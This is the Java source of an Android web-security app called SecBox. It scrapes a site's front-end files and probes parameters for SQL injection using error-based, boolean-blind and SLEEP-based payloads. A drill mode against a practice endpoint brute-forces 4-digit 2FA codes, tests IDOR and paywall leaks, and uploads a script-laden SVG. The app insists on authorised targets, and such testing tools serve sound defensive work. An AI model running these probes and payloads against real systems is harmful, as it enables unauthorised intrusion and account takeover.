package com.secbox.tool;

import android.app.Activity;
import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.view.View;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.TextView;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.net.HttpURLConnection;
import java.net.URI;
import java.net.URL;
import java.net.URLEncoder;
import java.util.ArrayList;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Set;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

/**
 * SecBox —— 前端抓取 + SQL 注入探测。
 * 仅用于你拥有或已获授权的目标。
 */
public class MainActivity extends Activity {

    private EditText etUrl, etParam, etRelay;
    private volatile String relayUrl = "";
    private TextView tvOut, tvStatus;
    private Button btnGrab, btnSqli, btnClear;
    private Button[] actionBtns;
    private android.widget.ScrollView scroller;
    private android.widget.ProgressBar pb;
    private LinearLayout chipsParam, chipsUrl;
    private final List<ParamParser.Param> params = new ArrayList<ParamParser.Param>();

    private final ExecutorService pool = Executors.newSingleThreadExecutor();
    private final StringBuilder logBuf = new StringBuilder();

    private static final Pattern REF_RE =
            Pattern.compile("(?:src|href)\\s*=\\s*[\"']([^\"']+)[\"']", Pattern.CASE_INSENSITIVE);
    private static final String[] ERR_SIGS = {
            "you have an error in your sql syntax", "warning: mysql", "mysql_fetch",
            "unclosed quotation mark", "quoted string not properly terminated",
            "pg_query", "postgresql", "ora-0", "sqlite error", "sqlstate",
            "microsoft ole db", "odbc sql server driver"
    };

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        setContentView(R.layout.main);
        Fetcher.ctx = getApplicationContext();
        HtmlSplit.maskOn = getSharedPreferences("secbox", 0).getBoolean("mask_keys", true);
        etUrl = (EditText) findViewById(R.id.url);
        etParam = (EditText) findViewById(R.id.param);
        etRelay = (EditText) findViewById(R.id.relay);
        chipsParam = (LinearLayout) findViewById(R.id.paramChips);
        chipsUrl = (LinearLayout) findViewById(R.id.urlChips);
        tvOut = (TextView) findViewById(R.id.out);
        tvStatus = (TextView) findViewById(R.id.status);
        btnGrab = (Button) findViewById(R.id.btnGrab);
        btnSqli = (Button) findViewById(R.id.btnSqli);
        btnClear = (Button) findViewById(R.id.btnClear);
        scroller = (android.widget.ScrollView) findViewById(R.id.scroller);
        pb = (android.widget.ProgressBar) findViewById(R.id.pb);
        findViewById(R.id.btnCopy).setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                String t = logBuf.toString();
                if (t.length() == 0) { say("还没有可复制的内容"); return; }
                android.content.ClipboardManager cm =
                        (android.content.ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
                cm.setPrimaryClip(android.content.ClipData.newPlainText("SecBox", t));
                say("已复制 " + t.length() + " 字符到剪贴板");
            }
        });
        actionBtns = new Button[]{
                btnGrab, btnSqli, btnClear,
                (Button) findViewById(R.id.btnIcp),
                (Button) findViewById(R.id.btnRecon),
                (Button) findViewById(R.id.btnReports),
                (Button) findViewById(R.id.btnProxy),
                (Button) findViewById(R.id.btnCrack),
                (Button) findViewById(R.id.btnTriage)
        };

        findViewById(R.id.btnCrack).setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                startActivity(new Intent(MainActivity.this, CrackActivity.class));
            }
        });
        findViewById(R.id.btnTriage).setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                startActivity(new Intent(MainActivity.this, TriageActivity.class));
            }
        });

        findViewById(R.id.btnIcp).setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                String u = etUrl.getText().toString().trim();
                String host = u;
                int p1 = host.indexOf("://");
                if (p1 >= 0) host = host.substring(p1 + 3);
                int p2 = host.indexOf('/');
                if (p2 >= 0) host = host.substring(0, p2);
                int p3 = host.indexOf(':');
                if (p3 >= 0) host = host.substring(0, p3);
                if (host.length() == 0) { say("先在上面填域名"); return; }
                android.content.ClipboardManager cm =
                        (android.content.ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
                cm.setPrimaryClip(android.content.ClipData.newPlainText("domain", host));
                say("已复制域名：" + host + "，正在打开工信部官网…");
                try {
                    startActivity(new Intent(Intent.ACTION_VIEW,
                            Uri.parse("https://beian.miit.gov.cn/#/Integrated/recordQuery")));
                } catch (Exception e) {
                    say("没找到浏览器，手动打开 beian.miit.gov.cn");
                }
            }
        });

        findViewById(R.id.btnProxy).setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                startActivity(new Intent(MainActivity.this, ProxyActivity.class));
            }
        });

        findViewById(R.id.btnReports).setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                startActivity(new Intent(MainActivity.this, ReportsActivity.class));
            }
        });





        say("SecBox 就绪。仅测试你拥有或已获授权的目标。");

        btnClear.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                logBuf.setLength(0);
                tvOut.setText("");
                tvStatus.setText("就绪");
            }
        });


        btnGrab.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                final String u = etUrl.getText().toString().trim();
                if (u.length() == 0) { say("先填网址或域名"); return; }
                new android.app.AlertDialog.Builder(MainActivity.this)
                        .setTitle("这次会发什么")
                        .setMessage("大约 40 个请求，全部只打向这一个目标：\n"
                                + "· 首页 1 次\n"
                                + "· 敏感路径 12 个（.git、.env、备份之类）\n"
                                + "· 注入探针：每个参数最多 11 次，最多 3 个参数\n"
                                + "· DNS / 子域 / 证书 / whois 各一次\n\n"
                                + "对方日志里会留下记录。只对自己的站或已获授权的目标用。\n\n"
                                + "SecBox 自己只要「网络」权限，不读通讯录、不读短信。")
                        .setPositiveButton("开始", new android.content.DialogInterface.OnClickListener() {
                            public void onClick(android.content.DialogInterface d, int w) { runCheck(u); }
                        })
                        .setNegativeButton("算了", null)
                        .show();
            }
        });

        btnSqli.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                final String url = etUrl.getText().toString().trim();
                String tmp = etParam.getText().toString().trim();
                if (tmp.length() == 0 && params.size() > 0) {
                    tmp = params.get(0).name;
                    etParam.setText(tmp);
                }
                final String p = tmp;
                if (url.length() == 0 || p.length() == 0) { say("URL 和参数名都要填"); return; }
                relayUrl = etRelay.getText().toString().trim();
                setBusy(true, "探测中…");
                pool.execute(new Runnable() {
                    public void run() { probeSqli(url, p); }
                });
            }
        });
    }

    private void runCheck(String u) {
        logBuf.setLength(0);
        tvOut.setText("");
        setBusy(true, "体检中…");
        say("开始体检：" + u);
        final long t0 = System.currentTimeMillis();
        SiteCheck.run(MainActivity.this, u, new SiteCheck.Cb() {
            public void line(String s) { say(s); }
            public void done() {
                setBusy(false, "完成");
                say("耗时 " + ((System.currentTimeMillis() - t0) / 1000) + " 秒，报告已存到「报告」页");
            }
        });
    }

    protected void onActivityResult(int req, int res, Intent data) {
        super.onActivityResult(req, res, data);
        if (req != 9 || res != RESULT_OK || data == null || data.getData() == null) return;
        Uri t = data.getData();
        try {
            getContentResolver().takePersistableUriPermission(t,
                    Intent.FLAG_GRANT_READ_URI_PERMISSION | Intent.FLAG_GRANT_WRITE_URI_PERMISSION);
        } catch (Exception ignored) { }
        SafStore.remember(this, t);
        say("保存目录已设：" + t.getLastPathSegment());
    }

    /* ---------------- 前端抓取 ---------------- */

    private void grabFrontend(String pageUrl) {
        try {
            say("== 抓取 " + pageUrl + (relayUrl.length() > 0 ? "（经中继）" : "（直连）"));
            Resp base = httpGet(pageUrl, 15000);
            if (base.code <= 0) { say("请求失败：" + base.err); setBusy(false, "失败"); return; }
            say("首页 " + base.code + "，" + base.body.length() + " 字节");

            List<ParamParser.Param> found = ParamParser.parse(pageUrl, base.body);
            List<String> eps = ParamParser.endpoints(pageUrl, base.body);
            fillParams(found, eps);
            say("解析到参数 " + found.size() + " 个，JS 端点 " + eps.size() + " 个");
            StringBuilder sb = new StringBuilder("  ");
            if (found.isEmpty()) {
                sb.append("页面里没有静态参数（可能是 SPA/纯接口），可把接口地址直接填进 URL 再解析");
            } else {
                for (int i = 0; i < Math.min(found.size(), 6); i++) {
                    if (i > 0) sb.append("，");
                    sb.append(found.get(i).name).append("[").append(found.get(i).where).append("]");
                }
                if (found.size() > 6) sb.append(" …");
            }
            say(sb.toString());

            Set<String> refs = new LinkedHashSet<String>();
            Matcher m = REF_RE.matcher(base.body);
            while (m.find()) {
                String r = m.group(1).trim();
                if (r.startsWith("data:") || r.startsWith("#") || r.startsWith("javascript:")) continue;
                refs.add(resolve(pageUrl, r));
            }
            say("发现引用 " + refs.size() + " 个");

            File dir = new File(getExternalFilesDir(null), "grab/" + hostOf(pageUrl));
            if (!dir.exists()) dir.mkdirs();

            int ok = 0, fail = 0, skip = 0;
            for (String ref : refs) {
                if (ok + fail >= 60) { skip++; continue; }
                String path = pathOf(ref);
                String name = path.substring(path.lastIndexOf('/') + 1);
                if (name.length() == 0) name = "index.html";
                if (name.indexOf('?') >= 0) name = name.substring(0, name.indexOf('?'));
                File f = new File(dir, name);
                Resp r = httpGet(ref, 12000);
                if (r.code <= 0 || r.body.length() == 0) { fail++; continue; }
                try {
                    FileOutputStream fos = new FileOutputStream(f);
                    fos.write(r.body.getBytes("UTF-8"));
                    fos.close();
                    ok++;
                    say("  + " + name + "  " + r.code + "  " + r.body.length() + "B");
                } catch (Exception e) { fail++; }
            }
            say("完成：成功 " + ok + "，失败 " + fail + "，跳过 " + skip);
            say("保存目录：" + dir.getAbsolutePath());

            // 拆解：写进私有目录，不用再选路径
            try {
                File out = new File(getExternalFilesDir(null), "SecBox/" + hostOf(pageUrl));
                if (!out.exists()) out.mkdirs();
                writeText(new File(out, "index.html"), base.body);
                HtmlSplit.Part part = HtmlSplit.split(base.body);
                writeText(new File(out, "拆解报告.md"), part.report);
                for (int i = 0; i < part.scripts.size() && i < 20; i++)
                    writeText(new File(out, "inline-" + (i + 1) + ".js"), part.scripts.get(i));
                for (int i = 0; i < part.styles.size() && i < 10; i++)
                    writeText(new File(out, "inline-" + (i + 1) + ".css"), part.styles.get(i));
                say("已拆好 → " + out.getAbsolutePath());
                say("  index.html · 拆解报告.md · 脚本 " + part.scripts.size() + " 段 · 样式 " + part.styles.size() + " 段");
            } catch (Exception e) {
                say("写文件失败：" + e.getMessage());
            }
            String drillBase = baseOf(pageUrl);
            String probe = drillGet(drillBase, "/gv/stats");
            if (probe != null && probe.contains("attempts=")) {
                say("");
                say("目标支持演练协议 → 跑红队链路");
                drillRun(drillBase);
            } else {
                say("");
                say("目标没有演练协议（/gv/stats 无响应），跳过红队链路");
            }
            setBusy(false, "抓取完成");
        } catch (Exception e) {
            say("出错了，本次操作已停止（" + (relayUrl.length() > 0 ? "经中继" : "直连") + "）");
            setBusy(false, "异常");
        }
    }

    private void fillParams(final List<ParamParser.Param> found, final List<String> eps) {
        runOnUiThread(new Runnable() {
            public void run() {
                params.clear();
                params.addAll(found);
                chipsParam.removeAllViews();
                chipsUrl.removeAllViews();
                int np = Math.min(found.size(), 30);
                for (int i = 0; i < np; i++) addChip(chipsParam, found.get(i).name, found.get(i).name, false);
                int ne = Math.min(eps.size(), 10);
                for (int i = 0; i < ne; i++) addChip(chipsUrl, "→" + shortUrl(eps.get(i)), eps.get(i), true);
            }
        });
    }

    /** 标签：点一下填进对应输入框，长按直接开始探测。 */
    private void addChip(LinearLayout bar, String label, final String value, final boolean toUrl) {
        float d = getResources().getDisplayMetrics().density;
        Button b = new Button(this);
        b.setText(label);
        b.setTextSize(12);
        b.setAllCaps(false);
        b.setTextColor(0xFFE7E9EE);
        b.setBackgroundColor(0xFF1B1F26);
        b.setPadding(Math.round(d * 10), 0, Math.round(d * 10), 0);
        b.setMinWidth(0);
        b.setMinimumWidth(0);
        b.setMinHeight(0);
        b.setMinimumHeight(0);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT, Math.round(d * 36));
        lp.rightMargin = Math.round(d * 6);
        b.setLayoutParams(lp);
        b.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                if (toUrl) etUrl.setText(value);
                else etParam.setText(value);
            }
        });
        b.setOnLongClickListener(new View.OnLongClickListener() {
            public boolean onLongClick(View v) {
                if (toUrl) {
                    etUrl.setText(value);
                    return true;
                }
                etParam.setText(value);
                String url = etUrl.getText().toString().trim();
                if (url.length() == 0) {
                    say("先填 URL");
                    return true;
                }
                relayUrl = etRelay.getText().toString().trim();
                final String target = url;
                final String pname = value;
                setBusy(true, "探测中…");
                pool.execute(new Runnable() {
                    public void run() {
                        probeSqli(target, pname);
                    }
                });
                return true;
            }
        });
        bar.addView(b);
    }

    private static String shortUrl(String u) {
        int i = u.indexOf('?');
        String s = i > 0 ? u.substring(0, i) : u;
        if (s.length() > 28) s = "…" + s.substring(s.length() - 27);
        return s;
    }

    /* ---------------- SQL 注入探测 ---------------- */

    private void probeSqli(String url, String param) {
        try {
            say("== 注入探测 " + url + " 参数=" + param);
            Resp b0 = httpGet(url, 12000);
            if (b0.code <= 0) { say("基线请求失败：" + b0.err); setBusy(false, "失败"); return; }
            say("基线 " + b0.code + "，" + b0.body.length() + " 字节，" + b0.ms + "ms");

            boolean found = false;

            // 1. 报错型
            String[] errPayloads = {"'", "\"", "')", "\\"};
            for (String p : errPayloads) {
                Resp r = httpGet(withParam(url, param, p), 12000);
                String low = r.body.toLowerCase();
                for (String sig : ERR_SIGS) {
                    if (low.indexOf(sig) >= 0) {
                        say("[+] 报错型：" + p + " → " + sig);
                        found = true;
                        break;
                    }
                }
                if (found) break;
            }
            if (!found) say("[-] 报错型：未命中");

            // 2. 布尔盲注：两轮取最小差值，压掉随机噪声
            int minDiff = Integer.MAX_VALUE;
            boolean codeChanged = false;
            for (int i = 0; i < 2; i++) {
                Resp t = httpGet(withParam(url, param, "1' AND '1'='1"), 12000);
                Resp f = httpGet(withParam(url, param, "1' AND '1'='2"), 12000);
                if (t.code <= 0 || f.code <= 0) continue;
                if (t.code != f.code) { codeChanged = true; break; }
                minDiff = Math.min(minDiff, Math.abs(t.body.length() - f.body.length()));
            }
            boolean diffHit = minDiff != Integer.MAX_VALUE && minDiff >= 32;
            if (codeChanged || diffHit) {
                say("[+] 布尔盲注：" + (codeChanged ? "状态码变化" : "长度差 " + minDiff));
                found = true;
            } else {
                say("[-] 布尔盲注：未命中（最小长度差 " + (minDiff == Integer.MAX_VALUE ? "-" : String.valueOf(minDiff)) + "）");
            }

            // 3. 时间盲注：基线取三次最小值，压掉抖动
            long tbMs = Long.MAX_VALUE;
            for (int i = 0; i < 3; i++) {
                long m = httpGet(withParam(url, param, "1"), 12000).ms;
                if (m > 0) tbMs = Math.min(tbMs, m);
            }
            if (tbMs == Long.MAX_VALUE) tbMs = 0;
            long t0 = System.currentTimeMillis();
            httpGet(withParam(url, param, "1' AND SLEEP(3)-- -"), 15000);
            long delta = System.currentTimeMillis() - t0;
            if (delta - tbMs > 2000) {
                say("[+] 时间盲注：延迟 " + (delta - tbMs) + "ms");
                found = true;
            } else {
                say("[-] 时间盲注：未命中");
            }

            say(found ? "结论：疑似存在注入" : "结论：未发现明显注入");
            setBusy(false, found ? "发现可疑点" : "完成");
        } catch (Exception e) {
            say("出错了，本次操作已停止（" + (relayUrl.length() > 0 ? "经中继" : "直连") + "）");
            setBusy(false, "异常");
        }
    }

    /* ---------------- 工具 ---------------- */

    private static class Resp {
        int code; String body = ""; long ms; String err = "";
    }

    private Resp httpGet(String u, int timeoutMs) {
        Fetcher.Resp f = Fetcher.get(u, timeoutMs, relayUrl);
        Resp r = new Resp();
        r.code = f.code;
        r.body = f.body;
        r.ms = f.ms;
        r.err = f.err;
        return r;
    }

    private static void writeText(File f, String s) throws Exception {
        FileOutputStream fos = new FileOutputStream(f);
        fos.write(s.getBytes("UTF-8"));
        fos.close();
    }

    private static String withParam(String base, String key, String value) {
        try {
            String v = URLEncoder.encode(value, "UTF-8");
            int q = base.indexOf('?');
            if (q < 0) return base + "?" + key + "=" + v;
            String head = base.substring(0, q);
            String query = base.substring(q + 1);
            StringBuilder sb = new StringBuilder(head).append("?");
            boolean replaced = false;
            String[] parts = query.split("&");
            for (int i = 0; i < parts.length; i++) {
                if (i > 0) sb.append("&");
                String part = parts[i];
                int eq = part.indexOf('=');
                String k = (eq < 0) ? part : part.substring(0, eq);
                if (k.equals(key)) { sb.append(key).append("=").append(v); replaced = true; }
                else sb.append(part);
            }
            if (!replaced) sb.append("&").append(key).append("=").append(v);
            return sb.toString();
        } catch (Exception e) {
            return base;
        }
    }

    private static String resolve(String base, String ref) {
        try { return new URI(base).resolve(ref).toString(); } catch (Exception e) { return ref; }
    }

    private static String hostOf(String u) {
        try { return new URL(u).getHost(); } catch (Exception e) { return "site"; }
    }

    private static String pathOf(String u) {
        try { return new URL(u).getPath(); } catch (Exception e) { return "/"; }
    }

    private volatile boolean drillStop;

    private String baseOf(String u) {
        try {
            URL x = new URL(u);
            int p = x.getPort();
            return x.getProtocol() + "://" + x.getHost() + (p > 0 ? ":" + p : "");
        } catch (Exception e) { return u; }
    }

    private String drillGet(String base, String p) {
        HttpURLConnection c = null;
        try {
            c = (HttpURLConnection) new URL(base + p).openConnection();
            c.setConnectTimeout(3000);
            c.setReadTimeout(4000);
            c.setRequestProperty("User-Agent", Cfg.DRILL_UA);
            InputStream in = c.getInputStream();
            ByteArrayOutputStream bo = new ByteArrayOutputStream();
            byte[] buf = new byte[4096];
            int n;
            while ((n = in.read(buf)) > 0) bo.write(buf, 0, n);
            in.close();
            return new String(bo.toByteArray(), "UTF-8");
        } catch (Exception e) {
            return "ERR:" + e;
        } finally {
            if (c != null) c.disconnect();
        }
    }

    private void drillRun(String base) {
        say("");
        say("[1] 2FA 穷举 —— 4 位码，0000 起顺序试");
        drillGet(base, "/gv/reset");
        long t0 = System.currentTimeMillis();
        String hit = null;
        int n = 0;
        for (int i = 0; i <= 9999 && !drillStop; i++) {
            String code = String.format("%04d", i);
            String r = drillGet(base, "/gv/2fa?code=" + code);
            n++;
            if (r.startsWith("OK")) { hit = code; break; }
            if (r.startsWith("BLOCKED")) {
                say("    [蓝队] 第 " + n + " 次被拦截，封禁 60 秒 → 演练中止");
                say("");
                say("结论：弱限速挡不住 4 位码；蓝队规则生效，红队出局。");
                return;
            }
        }
        long ms = Math.max(1, System.currentTimeMillis() - t0);
        if (hit != null) say("    命中 " + hit + "，用时 " + ms + "ms，共 " + n + " 次（约 " + (n * 1000L / ms) + " 次/秒）");
        else say("    跑完没命中（被中断）");

        say("");
        say("[2] IDOR —— uid=1 读别人的私信和订单");
        String r2 = drillGet(base, "/gv/msg?uid=1");
        if (r2.contains("晚上老地方")) say("    [泄露] " + r2.replace("|", " / "));
        else say("    [-] " + cut(r2));

        say("");
        say("[3] 付费墙 —— 未订阅访问创作者页");
        String r3 = drillGet(base, "/gv/post?u=alice&sub=0");
        if (r3.contains("VIP 正文")) say("    [泄露] 正文和 media 直链都在 HTML 里，只是 class=d-none");
        else say("    [-] 服务端已裁剪");

        say("");
        say("[4] 上传 —— .svg 带 script，看回源");
        String svg = "<svg xmlns=\"http://www.w3.org/2000/svg\"><script>alert(document.cookie)</script></svg>";
        try {
            String path = drillGet(base, "/gv/upload?n=evil.svg&d=" + URLEncoder.encode(svg, "UTF-8"));
            if (path.startsWith("/gv/file")) {
                String back = drillGet(base, path);
                say("    落盘 " + path + "，" + (back.contains("<script>") ? "脚本原样，可执行" : "已过滤"));
            } else say("    被拒：" + cut(path));
        } catch (Exception e) { say("    异常：" + e); }
        say("");
        say("演练结束。");
    }

    private String cut(String s) {
        if (s == null) return "";
        return s.length() > 120 ? s.substring(0, 120) + "…" : s;
    }

    /** 追加一行：只 append 新增内容，不整段重设，长日志也不卡；顺手滚到底。 */
    private void say(final String s) {
        runOnUiThread(new Runnable() {
            public void run() {
                if (isFinishing() || tvOut == null) return;
                if (logBuf.length() > 0) logBuf.append("\n");
                logBuf.append(s);
                if (logBuf.length() > 400000) {           // 防长跑吃内存
                    logBuf.setLength(0);
                    tvOut.setText("");
                }
                if (tvOut.getText().length() > 0) tvOut.append("\n");
                tvOut.append(s);
                if (scroller != null) {
                    scroller.post(new Runnable() {
                        public void run() { scroller.fullScroll(View.FOCUS_DOWN); }
                    });
                }
            }
        });
    }

    @Override
    protected void onDestroy() {
        drillStop = true;
        try { pool.shutdownNow(); } catch (Exception ignored) { }
        super.onDestroy();
    }

    private void setBusy(final boolean busy, final String status) {
        runOnUiThread(new Runnable() {
            public void run() {
                if (isFinishing()) return;
                if (actionBtns != null) {
                    for (Button b : actionBtns) {
                        if (b != null) b.setEnabled(!busy);
                    }
                }
                if (pb != null) pb.setVisibility(busy ? View.VISIBLE : View.GONE);
                tvStatus.setText(busy ? "● " + status : status);
                tvStatus.setTextColor(busy ? 0xFF2B6CB0 : 0xFF6B7488);
            }
        });
    }
}
